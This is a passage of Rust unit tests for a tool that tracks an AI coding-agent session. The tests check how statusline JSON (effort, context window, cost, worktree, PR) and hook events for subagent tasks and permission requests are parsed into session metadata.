        std::fs::write(&file, format!("{}\n", json!({"type":"user","uuid":"u1","message":{"role":"user","content":"tidy up"}}))).unwrap();
        let (second, mut row) = core.cv_join(&sid, &tail, || bash.into());
        assert!(second.prompt.is_some() && second.messages.len() == 1);
        assert!(row.try_recv().is_err(), "the new one has it all in its page");
        let heard: Vec<CvEvent> = std::iter::from_fn(|| pane.try_recv().ok()).collect();
        assert!(heard.iter().any(|e| matches!(e, CvEvent::Upsert { .. })), "the new line: {heard:?}");
        assert!(heard.iter().any(|e| matches!(e, CvEvent::Prompt { prompt: Some(p) } if Some(p) == second.prompt.as_ref())), "{heard:?}");
        let _ = std::fs::remove_dir_all(root);
    }

    #[tokio::test]
    async fn statusline_effort_is_kept_before_the_view_opens() {
        let root = std::env::temp_dir().join(format!("na-cv-test-{}-{}", std::process::id(), rand::random::<u32>()));
        std::fs::create_dir_all(&root).unwrap();
        let env = crate::env::LoginEnv { vars: Default::default(), shell: "/bin/sh".into(), home: root.clone() };
        let core = Core::load(crate::paths::Paths { root: root.clone() }, env);
        let sid: Id = "s1".into();
        core.cv_status(&sid, &json!({ "effort": { "level": "medium" } }));
        assert_eq!(core.cv_tail(&sid).st.lock().meta.effort.as_deref(), Some("medium"));
        assert_eq!(core.cv_tail(&sid).st.lock().meta.actions, Some(true));
        core.cv_status(&sid, &json!({ "effort": { "level": "bogus" } }));
        assert_eq!(core.cv_tail(&sid).st.lock().meta.effort.as_deref(), Some("medium"));
        // The rest of the statusline input.
        core.cv_status(
            &sid,
            &json!({
                "model": { "id": "claude-haiku-x", "display_name": "Haiku" },
                "context_window": { "context_window_size": 200000, "used_percentage": 13.5,
                    "current_usage": { "input_tokens": 10, "cache_read_input_tokens": 26000, "cache_creation_input_tokens": 990 } },
                "cost": { "total_cost_usd": 0.42, "total_duration_ms": 9000, "total_api_duration_ms": 4000, "total_lines_added": 5, "total_lines_removed": 2 },
                "fast_mode": false, "thinking": { "enabled": true }, "output_style": { "name": "default" }, "version": "2.1.316",
                "session_name": "fix-bug", "workspace": { "added_dirs": ["/tmp/other"] },
                "worktree": { "name": "wt", "path": "/tmp/wt", "branch": "feat" },
                "pr": { "number": 12, "url": "https://example.com/pr/12", "review_state": "approved" }
            }),
        );
        {
            let tail = core.cv_tail(&sid);
            let st = tail.st.lock();
            let m = &st.meta;
            assert_eq!((m.context_window, m.context_pct, m.context_tokens), (Some(200000), Some(13.5), Some(27000)));
            assert_eq!((m.cost_usd, m.duration_ms, m.lines_added, m.lines_removed), (Some(0.42), Some(9000), Some(5), Some(2)));
            assert_eq!(
                (m.fast, m.thinking, m.version.as_deref(), m.session_name.as_deref()),
                (Some(false), Some(true), Some("2.1.316"), Some("fix-bug"))
            );
            assert_eq!(m.worktree.as_ref().map(|w| w.branch.as_deref()), Some(Some("feat")));
            assert_eq!(m.pr.as_ref().map(|p| (p.number, p.state.as_deref())), Some((12, Some("approved"))));
            assert_eq!(m.added_dirs, vec!["/tmp/other"]);
            assert_eq!(m.model.as_deref(), Some("claude-haiku-x"));
        }
        // Subagent rows and hooks feed the task list.
        core.cv_hook(
            &sid,
            "subagent-statusline",
            &json!({ "tasks": [{ "id": "a77", "type": "local_agent", "description": "Scan", "label": "Grep foo", "status": "running" }] }),
        );
        core.cv_hook(
            &sid,
            "PermissionRequest",
            &json!({ "tool_name": "Bash", "tool_input": { "command": "ls" }, "agent_id": "a77", "agent_type": "Explore" }),
        );
        {
            let tail = core.cv_tail(&sid);
            let st = tail.st.lock();
            assert_eq!(st.tasks.get("a77").and_then(|t| t.label.clone()).as_deref(), Some("Grep foo"));
            assert_eq!(st.meta.tasks_running, Some(1));
            assert!(st.asks.coming(Instant::now()), "a dialog is on its way");
        }
        core.cv_hook(&sid, "SubagentStop", &json!({ "agent_id": "a77" }));
        assert_eq!(core.cv_tail(&sid).st.lock().tasks.get("a77").map(|t| t.status.clone()).as_deref(), Some("completed"));
        let _ = std::fs::remove_dir_all(root);
    }
}
